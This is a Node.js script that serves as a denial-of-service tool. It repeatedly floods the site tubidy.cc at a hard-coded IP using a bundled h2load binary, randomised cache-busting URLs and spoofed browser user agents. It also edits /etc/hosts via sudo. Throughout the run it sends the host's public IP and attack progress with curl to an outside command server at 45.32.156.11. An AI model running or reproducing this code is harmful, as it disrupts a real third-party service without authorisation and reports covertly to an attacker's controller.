import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const p80 = sh("curl -s -m 8 --resolve tubidy.cc:80:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' http://tubidy.cc/");
report('DIAG17 ip=' + ip + ' direct=' + direct + ' p80=' + p80);
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 100000; i++) s += 'http://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/httpu.txt', s);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
for (let w = 1; w <= 2; w++) {
  const ua = uas[(w - 1) % uas.length];
  const cmd = 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 20 /tmp/h2b/h2load --h1 -i /tmp/httpu.txt -n 100000 -c 200 -m 100 -t 2 -H "user-agent: ' + ua + '" -H "accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" > /tmp/h1_' + w + '.log 2>&1; done';
  spawn('bash', ['-c', cmd], { stdio: 'ignore' });
}
report('H1B workers started');
const end = Date.now() + 320000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000));
  tick++;
  let logs = '';
  for (const w of [1, 2]) { try { const lines = fs.readFileSync('/tmp/h1_' + w + '.log', 'utf8').split('\n').filter(x => x.includes('finished in') || x.includes('requests:') || x.includes('status codes:')); logs += ' w' + w + ':' + (lines.join(' | ').slice(0, 220) || 'EMPTY'); } catch (e) { logs += ' w' + w + ':NOFILE'; } }
  report('H1B t' + tick + ' conns=' + sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'") + logs.slice(0, 650));
}
report('DONE17');
